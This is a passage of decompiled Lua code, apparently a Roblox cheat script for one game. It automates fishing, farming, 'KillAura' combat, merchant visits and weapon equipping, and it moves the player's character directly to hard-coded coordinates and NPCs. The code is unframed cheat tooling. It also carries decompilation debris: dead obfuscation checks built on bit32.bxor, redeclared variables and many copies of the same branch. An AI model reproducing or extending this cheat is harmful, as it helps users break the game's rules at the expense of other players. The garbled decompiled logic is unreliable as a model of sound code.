								0.953736961,
								-0.000639897247,
								0.999999821,
								-6.96760326e-05,
								-0.953736782,
								-0.000589346106,
								0.300642252
							)
						else
							r6 = CFrame.new(
								-15.0580778,
								4.21153259,
								-1423.65332,
								0.0755246133,
								-1.45095393e-08,
								-0.997143924,
								8.17793619e-08,
								1,
								-8.35705283e-09,
								0.997143924,
								-8.09146314e-08,
								0.0755246133
							)
						end
						getgenv().FishingSpotCF = r6
						if getgenv().UnequipRod then
							pcall(getgenv().UnequipRod, "heading back to the fishing spot")
							r8 = r22.Character
							if r8 then
								r8 = r22.Character:FindFirstChild("HumanoidRootPart")
							end
							state = 11
						else
							r7 = getgenv()
							r7.RodTravelHold = true
							if r22.Character then
								r8 = r22.Character:FindFirstChild("HumanoidRootPart")
								state = 11
							else
								return runTweenToCFrame()
							end
						end
					else
						r6 = CFrame.new(
							-6763.41016,
							27.0749931,
							9203.70215,
							0.225092813,
							-7.1990506e-08,
							-0.974337339,
							1.40619028e-08,
							1,
							-7.06380376e-08,
							0.974337339,
							2.19907736e-09,
							0.225092813
						)
						getgenv().FishingSpotCF = r6
						if getgenv().UnequipRod then
							pcall(getgenv().UnequipRod, "heading back to the fishing spot")
						else
							r7 = getgenv()
							r7.RodTravelHold = true
						end
						if r22.Character then
							r8 = r22.Character:FindFirstChild("HumanoidRootPart")
							state = 11
						else
							return runTweenToCFrame()
						end
					end
				elseif state == 11 then
					if game.PlaceId == 3978370137 then
						if r8 then
							if r8.Position.Y < -500 then
								runTweenToLeaveFishman()
							else
								return runTweenToCFrame()
							end
						else
							return runTweenToCFrame()
						end
					else
						return runTweenToCFrame()
					end
				elseif state == 13 then
					if r22.Character:FindFirstChild("Humanoid") then
						if r22.Character.Humanoid.Health <= 0 then
							state = 17
						elseif r8_2 then
							if r8_2.Position.Y > -500 then
								state = 17
							else
								state = 14
							end
						else
							state = 14
						end
					else
						state = 17
					end
				elseif state == 17 then
					if getgenv().AutoFishing then
						if not r22.Character then
							return
						end
						if not r22.Character:FindFirstChild("Humanoid") then
							return
						end
						health = r22.Character.Humanoid.Health
					else
						return
					end
					if health <= 0 then
						return
					end
					TweenToCFrame({
						CFrame = r6,
						Speed = getgenv().TweenSpeedFishing or 110,
						StopDistance = 5,
						TeleportOnClose = true,
						TeleportDistance = 5,
					})
					return
				elseif state == 14 then
					if getgenv().AutoFishing then
						runTweenToLeaveFishman()
					else
						state = 17
					end
				end
			end
		end
	end
	fab_pc7622 = function(upv1)
		return function(...)
			local fishingSpotCF = getgenv().FishingSpotCF
			if fishingSpotCF then
				local character = upv1.Character
				if character then
					local humanoidRootPart = character:FindFirstChild("HumanoidRootPart")
					if humanoidRootPart then
						return (fishingSpotCF.Position - humanoidRootPart.Position).Magnitude <= (getgenv().FishingSpotRange or 25)
					end
				end
				return false
			end
			return true
		end
	end
	makeTweenToRodShop = function()
		return function(...)
			if not r13() then
				return
			end
			local r2_1, r3, loopExit6, enabled, r3_2
			local function updateEnabled()
				task.wait()
				enabled = r69.Enabled
				r3_2 = not enabled
				if enabled then
					if not getgenv().AutoFishing then
						loopExit6 = 1
						return 1
					end
				elseif r3_2 then
					return 1
				end
			end
			if r22.Character then
				local child = r22.Character:FindFirstChild("HumanoidRootPart")
				if child and (child.Position.Y < -500) then
					local autoFishing
					while true do
						if not r69.Enabled then
							TweenToLeaveFishman()
						end
						task.wait(1)
						local r8_1 = r22.Character
						local loopExit3, Character2, loopExit2, Character
						local function runTweenToLeaveFishman2()
							loopExit3 = nil
							while true do
								r8_1 = r22.Character:FindFirstChild("HumanoidRootPart")
								loopExit2 = nil
								while true do
									if r22.Character then
										if not r22.Character:FindFirstChild("Humanoid") then
											loopExit2 = 1
											break
										end
										if r22.Character.Humanoid.Health <= 0 then
											loopExit2 = 1
											break
										end
										if r8_1 then
											loopExit2 = 2
											break
										end
										if not getgenv().AutoFishing then
											loopExit2 = 1
											break
										end
										if not r69.Enabled then
											TweenToLeaveFishman()
										end
										task.wait(1)
										r8_1 = r22.Character
										if not r8_1 then
											continue
										end
										break
									end
									loopExit2 = 1
									break
								end
								if loopExit2 == 1 then
									loopExit3 = 1
									break
								end
								if loopExit2 ~= 2 then
									continue
								end
								break
							end
							if loopExit3 == 1 then
								autoFishing = getgenv().AutoFishing
								return 1
							end
						end
						if r8_1 then
							local exitBranch = runTweenToLeaveFishman2()
							if exitBranch == 1 then
								break
							end
						else
							if not r22.Character then
								autoFishing = getgenv().AutoFishing
								break
							end
							local loopExit = nil
							while true do
								if r22.Character:FindFirstChild("Humanoid") then
									if r22.Character.Humanoid.Health <= 0 then
										loopExit = 1
										break
									end
									if r8_1 then
										loopExit = 2
										break
									end
									if not getgenv().AutoFishing then
										loopExit = 1
										break
									end
									if not r69.Enabled then
										TweenToLeaveFishman()
									end
									task.wait(1)
									r8_1 = r22.Character
									if not r8_1 then
										if r22.Character then
											continue
										end
										loopExit = 1
										break
									end
									break
								end
								loopExit = 1
								break
							end
							if loopExit == 1 then
								autoFishing = getgenv().AutoFishing
								break
							end
							if loopExit ~= 2 then
								local exitBranch = runTweenToLeaveFishman2()
								if exitBranch == 1 then
									break
								end
							end
						end
						if r8_1.Position.Y > -500 then
							autoFishing = getgenv().AutoFishing
							break
						end
						if getgenv().AutoFishing then
							continue
						end
						autoFishing = getgenv().AutoFishing
						break
					end
					if not autoFishing then
						return
					end
					if not r22.Character then
						return
					end
					if not r22.Character:FindFirstChild("Humanoid") then
						return
					end
					if r22.Character.Humanoid.Health <= 0 then
						return
					end
				end
				r2_1 = TweenToCFrame
				r3 = { CFrame = r8 }
				local r6_1 = getgenv().TweenSpeedFishing
				if r6_1 then
					r3.Speed = r6_1
					r3.StopDistance = 5
					r3.TeleportOnClose = true
					r3.TeleportDistance = 5
					r2_1(r3)
					loopExit6 = nil
					while true do
						local exitBranch = updateEnabled()
						if exitBranch == 1 then
							break
						end
					end
					if loopExit6 == 1 then
						if getgenv().AutoFishing then
							return
						end
					elseif getgenv().AutoFishing then
						return
					end
				else
					r6_1 = 110
					r3.Speed = r6_1
					r3.StopDistance = 5
					r3.TeleportOnClose = true
					r3.TeleportDistance = 5
					r2_1(r3)
					loopExit6 = nil
					while true do
						local exitBranch = updateEnabled()
						if exitBranch == 1 then
							break
						end
					end
					if getgenv().AutoFishing then
						return
					end
				end
			else
				r2_1 = TweenToCFrame
				r3 = { CFrame = r8 }
				local TweenSpeedFishing = getgenv().TweenSpeedFishing
				if TweenSpeedFishing then
					r3.Speed = TweenSpeedFishing
					r3.StopDistance = 5
					r3.TeleportOnClose = true
					r3.TeleportDistance = 5
					r2_1(r3)
					local loopExit4 = nil
					while true do
						task.wait()
						local Enabled = r69.Enabled
						local r3_1 = not Enabled
						if Enabled then
							loopExit4 = 1
							break
						end
						if r3_1 then
							break
						end
					end
					if loopExit4 == 1 then
						if not getgenv().AutoFishing then
							if getgenv().AutoFishing then
								return
							end
						else
							local loopExit5 = nil
							while true do
								task.wait()
								enabled = r69.Enabled
								r3_2 = not enabled
								if enabled then
									if not getgenv().AutoFishing then
										loopExit5 = 1
										break
									end
								elseif r3_2 then
									break
								end
							end
							if loopExit5 == 1 then
								if getgenv().AutoFishing then
									return
								end
							elseif getgenv().AutoFishing then
								return
							end
						end
					else
						if getgenv().AutoFishing then
							return
						end
					end
				else
					r3.Speed = 110
					r3.StopDistance = 5
					r3.TeleportOnClose = true
					r3.TeleportDistance = 5
					r2_1(r3)
					loopExit6 = nil
					while true do
						local exitBranch = updateEnabled()
						if exitBranch == 1 then
							break
						end
					end
					if getgenv().AutoFishing then
						return
					end
				end
			end
			r70()
			return
		end
	end
	makeTweenToYetiSafePlace = function()
		return function(...)
			local r19 = CFrame.new(
				-4253.10254,
				169.4823,
				-2957.52173,
				-0.216795787,
				5.73387808e-08,
				0.976216972,
				7.7749398e-08,
				1,
				-4.14693062e-08,
				-0.976216972,
				6.69099123e-08,
				-0.216795787
			)
			if r22.Character then
				local child = r22.Character:FindFirstChild("HumanoidRootPart")
				if child and child.Position.Y < -500 then
					TweenToLeaveFishman()
					if not getgenv().haki then
						return
					end
					if not r22.Character then
						return
					end
					local character = r22.Character
					if not character:FindFirstChild("Humanoid") then
						return
					end
					if r22.Character.Humanoid.Health <= 0 then
						return
					end
				end
			end
			TweenToCFrame({
				CFrame = r19,
				Speed = getgenv().TweenSpeedMaster or 110,
				StopDistance = 5,
				TeleportOnClose = true,
				TeleportDistance = 5,
			})
		end
	end
	fab_pc7657 = function(upv2, upv3, upv4, upv5)
		return function(...)
			if getgenv().EndFishingSession then
				pcall(getgenv().EndFishingSession)
			else
				getgenv().IsFishing = false
			end
			if getgenv().UnequipRod then
				pcall(getgenv().UnequipRod, "heading to the merchant")
			else
				getgenv().RodTravelHold = true
			end
			local compassGuider = upv2:FindFirstChild("CompassGuider")
			if not (compassGuider) then return end
			local travelingMerchant = compassGuider:FindFirstChild("Traveling Merchant")
			if not (travelingMerchant) then return end
			local r5
			if travelingMerchant:IsA("CFrameValue") then
				r5 = travelingMerchant.Value
			else
				if not travelingMerchant:IsA("Vector3Value") then
					return
				end
				r5 = CFrame.new(travelingMerchant.Value)
				if not upv3 then
					return
				end
			end
			TweenToCFrame({
				CFrame = r5,
				Speed = getgenv().TweenSpeedMerchant or 110,
				StopDistance = 5,
				TeleportOnClose = true,
				TeleportDistance = 5,
			})
			local r6_3 = function()
				repeat
					task.wait()
				until upv4.Enabled == false
				upv5()
				getgenv().AlreadyTweenFishing = false
			end
			task.spawn(r6_3)
			return
		end
	end
	fab_pc7658 = function()
		return function(...)
			local NPCs = workspace:FindFirstChild("NPCs")
			if NPCs then
				local r7
				if r17 then
					r7 = r17:lower() or ""
				else
					r7 = ""
				end
				for _, r3_1 in pairs(NPCs:GetChildren()) do
					local r10 = r3_1.Name == r17
					if r10 then
						if not r10 then
							continue
						end
					else
						r10 = r7 ~= ""
						if r10 then
							if not string.find(r3_1.Name:lower(), r7, 1, true) then
								continue
							end
						elseif not r10 then
							continue
						end
					end
					local Humanoid = r3_1:FindFirstChildOfClass("Humanoid")
					local r21_1 = r3_1:FindFirstChild("HumanoidRootPart")
					if not (r21_1) then
						r21_1 = r3_1.PrimaryPart
					end
					if not Humanoid then
						continue
					end
					if (Humanoid.Health > 0) and r21_1 then
						return true
					end
				end
				return false
			end
			return false
		end
	end
	fab_pc7659 = function()
		return function(...)
			do
				local r118, r120, r119
				local function fnR1324(...)
					if bit32.bxor(r119, 531278323) ~= 383504539 then
						r119 = bit32.bxor(r119, 3249431419)
					end
					r118:EquipTool(r120)
				end
				local r118, r120, r119
				local function fnR1266(...)
					if not r118 then
						return
					end
					if bit32.bxor(r119, 437367893) == 394496341 then
						r119 = bit32.bxor(r119, 1303558397)
					end
					r120:UnequipTools()
					return
				end
			end
			local r13 = Char()
			if not r13 then
				return
			end
			local Humanoid = r13:FindFirstChild("Humanoid")
			if not Humanoid then
				return
			end
			if Humanoid.Health <= 0 then
				return
			end
			if not getgenv().WeaponType then
				getgenv().WeaponType = "Melee"
			end
			local swords, r2_1, r3, r4, r11, r4_5, r4_6, r5_4, r6, r7, r3_2, loopExit, Backpack, loopExit2, Backpack2, r9_2, Character, humanoid, Character3, Character2
			local function findFirstChild3(r7_1)
				r3_2 = r22.Backpack:FindFirstChild(r7_1.Name)
				if r3_2 then
					loopExit = 1
					return 1
				end
				r3_2 = nil
			end
			local function findFirstChild4()
				if r13:FindFirstChild(r4_5.Name) then
					r11 = true
					return 1
				end
				local ok26, v26_2, v26_3 = v_1()
				if ok26 then
					r4_5 = v26_3
					return 2
				end
				return 1
			end
			local function findHumanoid()
				task.wait(0.25)
				Humanoid:EquipTool(r3_2)
				task.wait()
				r9_2 = r13:FindFirstChild(r3_2.Name)
				if (not r9_2) and game.Players.LocalPlayer.Character then
					humanoid = game.Players.LocalPlayer.Character:FindFirstChild("Humanoid")
					while humanoid do
						if not (game.Players.LocalPlayer.Character:FindFirstChild("Humanoid").Health <= 0) then
							task.wait()
							if (not r13:FindFirstChild(r3_2.Name)) and game.Players.LocalPlayer.Character then
								humanoid = game.Players.LocalPlayer.Character:FindFirstChild("Humanoid")
								continue
							end
						end
						break
					end
				end
				return
			end
			if getgenv().WeaponType ~= "Melee" then
				if getgenv().WeaponType == "Sword" then
					swords = r130.Modules.SwordHandle.Swords
					r2_1, r3, r4 = pairs(swords:GetChildren())
					r11 = false
					local ok27, v27_2, v27_3 = v_1()
					if ok27 then
						r4_5 = v27_3
						while true do
							local exitBranch = findFirstChild4()
							if exitBranch == 1 then
								break
							elseif exitBranch == 2 then
								continue
							end
						end
						if r11 then
							return
						end
					end
					r4_6 = pairs
					r5_4, r6, r7 = r4_6(swords:GetChildren())
					r3_2 = nil
					loopExit = nil
					for _, r7_1 in r5_4, r6, r7 do
						local exitBranch = findFirstChild3(r7_1)
						if exitBranch == 1 then
							break
						end
					end
					if loopExit == 1 then
						while true do
							if r3_2:IsA("Tool") then
								break
							end
							loopExit2 = nil
							while true do
								r3_2 = nil
								local ok25, v25_2, v25_3 = v_1()
								if ok25 then
									r3_2 = r22.Backpack:FindFirstChild((v25_3).Name)
									if not r3_2 then
										continue
									end
									break
								end
								loopExit2 = 1
								break
							end
							if loopExit2 == 1 then
								break
							end
						end
						if r3_2 then
							return findHumanoid()
						end
					elseif r3_2 then
						return findHumanoid()
					end
					return
				end
			else
				if r118(r13) then
					return
				end
				if r120() then
					if r13:FindFirstChildOfClass("Tool") then
						pcall(function()
							if r167 then
								Humanoid:UnequipTools()
								return
							end
						end)
						task.wait(0.15)
						local r4_2 = r120()
						if r4_2 then
							task.wait(0.25)
							Humanoid:EquipTool(r4_2)
							local loopExit3 = nil
							while true do
								task.wait()
								if r13:FindFirstChild(r4_2.Name) then
									loopExit3 = 1
									break
								end
								if game.Players.LocalPlayer.Character then
									if not game.Players.LocalPlayer.Character:FindFirstChild("Humanoid") then
										loopExit3 = 2
										break
									end
									if game.Players.LocalPlayer.Character:FindFirstChild("Humanoid").Health <= 0 then
										loopExit3 = 3
										break
									end
									continue
								end
								break
							end
							if loopExit3 == 1 then
								if getgenv().WeaponType == "Sword" then
									swords = r130.Modules.SwordHandle.Swords
									r2_1, r3, r4 = pairs(swords:GetChildren())
									r11 = false
									local ok24, v24_2, v24_3 = v_1()
									if ok24 then
										r4_5 = v24_3
										while true do
											local exitBranch = findFirstChild4()
											if exitBranch == 1 then
												break
											elseif exitBranch == 2 then
												continue
											end
										end
										if r11 then
											return
										end
									end
									r4_6 = pairs
									r5_4, r6, r7 = r4_6(swords:GetChildren())
									r3_2 = nil
									loopExit = nil
									for _, r7_1 in r5_4, r6, r7 do
										local exitBranch = findFirstChild3(r7_1)
										if exitBranch == 1 then
											break
										end
									end
									if loopExit == 1 then
										while true do
											if r3_2:IsA("Tool") then
												break
											end
											loopExit2 = nil
											while true do
												r3_2 = nil
												local ok22, v22_2, v22_3 = v_1()
												if ok22 then
													r3_2 = r22.Backpack:FindFirstChild((v22_3).Name)
													if not r3_2 then
														continue
													end
													break
												end
												loopExit2 = 1
												break
											end
											if loopExit2 == 1 then
												break
											end
										end
										if r3_2 then
											return findHumanoid()
										end
									elseif r3_2 then
										return findHumanoid()
									end
									return
								end
							elseif loopExit3 == 2 then
								if getgenv().WeaponType == "Sword" then
									swords = r130.Modules.SwordHandle.Swords
									r2_1, r3, r4 = pairs(swords:GetChildren())
									r11 = false
									local ok21, v21_2, v21_3 = v_1()
									if ok21 then
										r4_5 = v21_3
										while true do
											local exitBranch = findFirstChild4()
											if exitBranch == 1 then
												break
											elseif exitBranch == 2 then
												continue
											end
										end
										if r11 then
											return
										end
									end
									r4_6 = pairs
									r5_4, r6, r7 = r4_6(swords:GetChildren())
									r3_2 = nil
									loopExit = nil
									for _, r7_1 in r5_4, r6, r7 do
										local exitBranch = findFirstChild3(r7_1)
										if exitBranch == 1 then
											break
										end
									end
									if loopExit == 1 then
										while true do
											if r3_2:IsA("Tool") then
												break
											end
											loopExit2 = nil
											while true do
												r3_2 = nil
												local ok19, v19_2, v19_3 = v_1()
												if ok19 then
													r3_2 = r22.Backpack:FindFirstChild((v19_3).Name)
													if not r3_2 then
														continue
													end
													break
												end
												loopExit2 = 1
												break
											end
											if loopExit2 == 1 then
												break
											end
										end
										if r3_2 then
											return findHumanoid()
										end
									elseif r3_2 then
										return findHumanoid()
									end
									return
								end
							elseif loopExit3 == 3 then
								if getgenv().WeaponType == "Sword" then
									swords = r130.Modules.SwordHandle.Swords
									r2_1, r3, r4 = pairs(swords:GetChildren())
									r11 = false
									local ok18, v18_2, v18_3 = v_1()
									if ok18 then
										r4_5 = v18_3
										while true do
											local exitBranch = findFirstChild4()
											if exitBranch == 1 then
												break
											elseif exitBranch == 2 then
												continue
											end
										end
										if r11 then
											return
										end
									end
									r4_6 = pairs
									r5_4, r6, r7 = r4_6(swords:GetChildren())
									r3_2 = nil
									loopExit = nil
									for _, r7_1 in r5_4, r6, r7 do
										local exitBranch = findFirstChild3(r7_1)
										if exitBranch == 1 then
											break
										end
									end
									if loopExit == 1 then
										while true do
											if r3_2:IsA("Tool") then
												break
											end
											loopExit2 = nil
											while true do
												r3_2 = nil
												local ok16, v16_2, v16_3 = v_1()
												if ok16 then
													r3_2 = r22.Backpack:FindFirstChild((v16_3).Name)
													if not r3_2 then
														continue
													end
													break
												end
												loopExit2 = 1
												break
											end
											if loopExit2 == 1 then
												break
											end
										end
										if r3_2 then
											return findHumanoid()
										end
									elseif r3_2 then
										return findHumanoid()
									end
									return
								end
							elseif getgenv().WeaponType == "Sword" then
								swords = r130.Modules.SwordHandle.Swords
								r2_1, r3, r4 = pairs(swords:GetChildren())
								r11 = false
								local ok15, v15_2, v15_3 = v_1()
								if ok15 then
									r4_5 = v15_3
									while true do
										local exitBranch = findFirstChild4()
										if exitBranch == 1 then
											break
										elseif exitBranch == 2 then
											continue
										end
									end
									if r11 then
										return
									end
								end
								r4_6 = pairs
								r5_4, r6, r7 = r4_6(swords:GetChildren())
								r3_2 = nil
								loopExit = nil
								for _, r7_1 in r5_4, r6, r7 do
									local exitBranch = findFirstChild3(r7_1)
									if exitBranch == 1 then
										break
									end
								end
								if loopExit == 1 then
									while true do
										if r3_2:IsA("Tool") then
											break
										end
										loopExit2 = nil
										while true do
											r3_2 = nil
											local ok13, v13_2, v13_3 = v_1()
											if ok13 then
												r3_2 = r22.Backpack:FindFirstChild((v13_3).Name)
												if not r3_2 then
													continue
												end
												break
											end
											loopExit2 = 1
											break
										end
										if loopExit2 == 1 then
											break
										end
									end
									if r3_2 then
										return findHumanoid()
									end
								elseif r3_2 then
									return findHumanoid()
								end
								return
							end
							return
						end
					else
						local r4_3 = r120()
						if r4_3 then
							task.wait(0.25)
							Humanoid:EquipTool(r4_3)
							task.wait()
							if r13:FindFirstChild(r4_3.Name) then
								if getgenv().WeaponType ~= "Sword" then
									return
								end
								swords = r130.Modules.SwordHandle.Swords
								r2_1, r3, r4 = pairs(swords:GetChildren())
								r11 = false
								local ok12, v12_2, v12_3 = v_1()
								if ok12 then
									r4_5 = v12_3
									local loopExit4 = nil
									while true do
										if r13:FindFirstChild(r4_5.Name) then
											loopExit4 = 1
											break
										end
										local ok11, v11_2, v11_3 = v_1()
										if ok11 then
											r4_5 = v11_3
											continue
										end
										break
									end
									if loopExit4 == 1 then
										r11 = true
										if r11 then
											return
										end
									elseif r11 then
										return
									end
								end
								r4_6 = pairs
								r5_4, r6, r7 = r4_6(swords:GetChildren())
								r3_2 = nil
								loopExit = nil
								for _, r7_1 in r5_4, r6, r7 do
									local exitBranch = findFirstChild3(r7_1)
									if exitBranch == 1 then
										break
									end
								end
								if loopExit == 1 then
									while true do
										if r3_2:IsA("Tool") then
											break
										end
										loopExit2 = nil
										while true do
											r3_2 = nil
											local ok10, v10_2, v10_3 = v_1()
											if ok10 then
												r3_2 = r22.Backpack:FindFirstChild((v10_3).Name)
												if not r3_2 then
													continue
												end
												break
											end
											loopExit2 = 1
											break
										end
										if loopExit2 == 1 then
											break
										end
									end
									if r3_2 then
										return findHumanoid()
									end
								elseif r3_2 then
									return findHumanoid()
								end
								return
							end
							if game.Players.LocalPlayer.Character then
								if game.Players.LocalPlayer.Character:FindFirstChild("Humanoid") then
									while not (game.Players.LocalPlayer.Character:FindFirstChild("Humanoid").Health <= 0) do
										task.wait()
										if
											((not r13:FindFirstChild(r4_3.Name)) and game.Players.LocalPlayer.Character)
											and game.Players.LocalPlayer.Character:FindFirstChild("Humanoid")
										then
											continue
										end
										break
									end
									if getgenv().WeaponType ~= "Sword" then
										return
									end
									swords = r130.Modules.SwordHandle.Swords
									r2_1, r3, r4 = pairs(swords:GetChildren())
									r11 = false
									local ok9, v9_2, v9_3 = v_1()
									if ok9 then
										r4_5 = v9_3
										while true do
											local exitBranch = findFirstChild4()
											if exitBranch == 1 then
												break
											elseif exitBranch == 2 then
												continue
											end
										end
										if r11 then
											return
										end
									end
									r4_6 = pairs
									r5_4, r6, r7 = r4_6(swords:GetChildren())
									r3_2 = nil
									loopExit = nil
									for _, r7_1 in r5_4, r6, r7 do
										local exitBranch = findFirstChild3(r7_1)
										if exitBranch == 1 then
											break
										end
									end
									if loopExit == 1 then
										while true do
											if r3_2:IsA("Tool") then
												break
											end
											loopExit2 = nil
											while true do
												r3_2 = nil
												local ok7, v7_2, v7_3 = v_1()
												if ok7 then
													r3_2 = r22.Backpack:FindFirstChild((v7_3).Name)
													if not r3_2 then
														continue
													end
													break
												end
												loopExit2 = 1
												break
											end
											if loopExit2 == 1 then
												break
											end
										end
										if r3_2 then
											return findHumanoid()
										end
									elseif r3_2 then
										return findHumanoid()
									end
									return
								end
								if getgenv().WeaponType ~= "Sword" then
									return
								end
								swords = r130.Modules.SwordHandle.Swords
								r2_1, r3, r4 = pairs(swords:GetChildren())
								r11 = false
								local ok6, v6_2, v6_3 = v_1()
								if ok6 then
									r4_5 = v6_3
									while true do
										local exitBranch = findFirstChild4()
										if exitBranch == 1 then
											break
										elseif exitBranch == 2 then
											continue
										end
									end
									if r11 then
										return
									end
								end
								r4_6 = pairs
								r5_4, r6, r7 = r4_6(swords:GetChildren())
								r3_2 = nil
								loopExit = nil
								for _, r7_1 in r5_4, r6, r7 do
									local exitBranch = findFirstChild3(r7_1)
									if exitBranch == 1 then
										break
									end
								end
								if loopExit == 1 then
									while true do
										if r3_2:IsA("Tool") then
											break
										end
										loopExit2 = nil
										while true do
											r3_2 = nil
											local ok4, v4_2, v4_3 = v_1()
											if ok4 then
												r3_2 = r22.Backpack:FindFirstChild((v4_3).Name)
												if not r3_2 then
													continue
												end
												break
											end
											loopExit2 = 1
											break
										end
										if loopExit2 == 1 then
											break
										end
									end
									if r3_2 then
										return findHumanoid()
									end
								elseif r3_2 then
									return findHumanoid()
								end
								return
							end
							if getgenv().WeaponType ~= "Sword" then
								return
							end
							swords = r130.Modules.SwordHandle.Swords
							r2_1, r3, r4 = pairs(swords:GetChildren())
							r11 = false
							local ok3, v3_2, v3_3 = v_1()
							if ok3 then
								r4_5 = v3_3
								while true do
									if r13:FindFirstChild(r4_5.Name) then
										r11 = true
										break
									end
									local ok2, v2_2, v2_3 = v_1()
									if ok2 then
										r4_5 = v2_3
										continue
									end
									break
								end
								if r11 then
									return
								end
							end
							r4_6 = pairs
							r5_4, r6, r7 = r4_6(swords:GetChildren())
							r3_2 = nil
							loopExit = nil
							for _, r7_1 in r5_4, r6, r7 do
								local exitBranch = findFirstChild3(r7_1)
								if exitBranch == 1 then
									break
								end
							end
							if loopExit == 1 then
								while not r3_2:IsA("Tool") do
									loopExit2 = nil
									while true do
										r3_2 = nil
										local ok1, v1_2, v1_3 = v_1()
										if ok1 then
											r3_2 = r22.Backpack:FindFirstChild((v1_3).Name)
											if not r3_2 then
												continue
											end
											break
										end
										loopExit2 = 1
										break
									end
									if loopExit2 == 1 then
										break
									end
								end
								if r3_2 then
									return findHumanoid()
								end
							elseif r3_2 then
								task.wait(0.25)
								Humanoid:EquipTool(r3_2)
								task.wait()
								if (not r13:FindFirstChild(r3_2.Name)) and game.Players.LocalPlayer.Character then
									humanoid = game.Players.LocalPlayer.Character:FindFirstChild("Humanoid")
									while humanoid do
										if not (game.Players.LocalPlayer.Character:FindFirstChild("Humanoid").Health <= 0) then
											task.wait()
											if (not r13:FindFirstChild(r3_2.Name)) and game.Players.LocalPlayer.Character then
												humanoid = game.Players.LocalPlayer.Character:FindFirstChild("Humanoid")
												continue
											end
										end
										break
									end
								end
								return
							end
							return
						end
					end
					return
				end
				if r119(r13) then
					return
				end
				local r2_2 = r121()
				if r2_2 then
					pcall(function()
						Humanoid:EquipTool(r2_2)
					end)
					return
				end
				return
			end
			return
		end
	end
	fab_pc7807 = function()
		return function(...)
			local upv1, upv3 = r22_3, r53_4
			local r17 = {}
			local r19 = {}
			local r9 = upv1.Character
			if r9 then
				r9 = r9:FindFirstChild("HumanoidRootPart")
			end
			local r2 = workspace
			local findFirstChild = r2.FindFirstChild
			local r11_1 = findFirstChild(r2, "NPCs")
			if r9 then
				if r11_1 then
					local r16 = {}
					for _, r4_1 in ipairs(r11_1:GetChildren()) do
						local findFirstChild = r4_1.FindFirstChild
						local r11_3 = findFirstChild(r4_1, "HumanoidRootPart")
						r11_3 = r11_3 or r4_1.PrimaryPart
						local findFirstChildOfClass = r4_1.FindFirstChildOfClass
						local r12_1 = findFirstChildOfClass(r4_1, "Humanoid")
						if r11_3 and r12_1 and 0 < r12_1.Health and not r19[r4_1.Name] and not upv3(r4_1) then
							local magnitude = (r11_3.Position - r9.Position).Magnitude
							local nPCListRange = getgenv().NPCListRange
							if nPCListRange then
								if magnitude <= nPCListRange then
									r19[r4_1.Name] = true
									table.insert(r16, { name = r4_1.Name, d = magnitude })
								end
							elseif magnitude <= 1500 then
								r19[r4_1.Name] = true
								table.insert(r16, { name = r4_1.Name, d = magnitude })
							end
						end
					end
					local r4_2 = function(arg1, s34)
						return arg1.d < s34.d
					end
					table.sort(r16, r4_2)
					local r5_1, r6, r7 = ipairs(r16)
					local t74_110_1 = table.pack(v_1())
					if t74_110_1[1] then
						local r7_1 = t74_110_1[3]
						while true do
							table.insert(r17, r7_1.name)
							local t105_120_1 = table.pack(v_1())
							if not (t105_120_1[1]) then
								break
							end
							r7_1 = t105_120_1[3]
						end
					end
					return r17
				end
				return r17
			end
			return r17
		end
	end
	fab_pc7694 = function(upv2, upv3, upv4, upv5, upv6)
		return function(...)
			local r8 = false
			while task.wait(0.5) do
				local r2 = getgenv().autofarm or getgenv().haki or getgenv().AutoFishing or getgenv().AutoMerchant or getgenv().StartTweenIsland
				if getgenv().TweenToNPC and getgenv().SelectedNPC then
					if getgenv().SelectedNPC ~= "None" and not r2 then
						r8 = true
						local character = upv4.Character
						if character then
							local humanoid = character:FindFirstChildOfClass("Humanoid")
							if humanoid and not (humanoid.Health <= 0) then
								if getgenv().NPCAutoEquip ~= false then
									pcall(upv5)
								end
								if not (upv2.Enabled or not upv6(getgenv().SelectedNPC)) then
									local r10 = TweenToMob2
									local r12 = {
										MobName = getgenv().SelectedNPC,
										BossKey = "NPC",
										Speed = getgenv().TweenSpeedMaster or 70,
									}
									local r6_2 = Vector3.new
									local nPCOffsetY = tonumber(getgenv().NPCOffsetY)
									r12.Offset = r6_2(0, nPCOffsetY or 9, 0)
									r12.Container = workspace:FindFirstChild("NPCs") or workspace
									r10(r12)
								end
							end
						end
					else
						if r8 and upv2.Enabled then
							upv3()
						end
						r8 = false
					end
				else
					if r8 and upv2.Enabled then
						upv3()
					end
					r8 = false
				end
			end
		end
	end
	fab_pc7697 = function(upv1, upv2, upv3)
		return function(...)
			while task.wait(1) do
				if getgenv().KillAura and not getgenv().TweenToNPC and not (getgenv().AutoFishing or not (#upv1(upv2()) > 0)) then
					pcall(upv3)
				end
			end
		end
	end
	fab_pc7842 = function()
		return function(arg1)
			for _, r3_1 in ipairs(arg1:GetChildren()) do
				if r3_1:IsA("Tool") and string.find(r3_1.Name:lower(), "rod") then
					return r3_1
				end
			end
		end
	end
	makeUnequipRod = function()
		return function(...)
			getgenv().RodTravelHold = true
			local r2 = r22.Character
			if not r2 then
				r2 = r23
				if not r2 then
					return false
				end
			end
			local Humanoid = r2:FindFirstChildOfClass("Humanoid")
			if Humanoid then
				if r17(r2) then
					pcall(function()
						Humanoid:UnequipTools()
					end)
					local r4_1 = tick() + 1
					while true do
						task.wait(0.05)
						local r5_2 = r17(r2)
						local r6 = not r5_2
						if r5_2 then
							if not (tick() > r4_1) then
								continue
							end
							break
						end
						if r6 then
							break
						end
					end
					local r2_1 = r17(r2) == nil
					getgenv().RodUnequips = (getgenv().RodUnequips or 0) + 1
					return r2_1
				end
				return true
			end
			return false
		end
	end
	fab_pc11465 = function()
		return function(...)
			local r6_1 = r130:FindFirstChild("Stats" .. r22.Name)
			local r12, r14, r4_2
			local function decodeJsonValue()
				r4_2 = function()
					r14 = game:GetService("HttpService"):JSONDecode(r12.Value)
				end
				pcall(r4_2)
			end
			if r6_1 then
				if r6_1:FindFirstChild("Inventory") then
					r12 = r6_1.Inventory:FindFirstChild("Inventory")
					r14 = {}
					if (r12 and r12.Value) and (r12.Value ~= "") then
						decodeJsonValue()
					end
				else
					r14 = {}
				end
			else
				r12 = r6_1
				r14 = {}
				if (r12 and r12.Value) and (r12.Value ~= "") then
					decodeJsonValue()
				end
			end
			local r7_3
			if type(getgenv().CurrentFishBait) ~= "table" then
				r7_3 = {}
			else
				r7_3 = getgenv().CurrentFishBait or {}
			end
			local r16 = {}
			local r2_1, r3_1, r4 = pairs(r7_3)
			local loopExit2 = nil
			local r3_2, r4_1
			local gen63 = __astra_forgen(r2_1, r3_1, r4)
			for _, r3_2, r4_1 in gen63 do
				local loopExit = nil
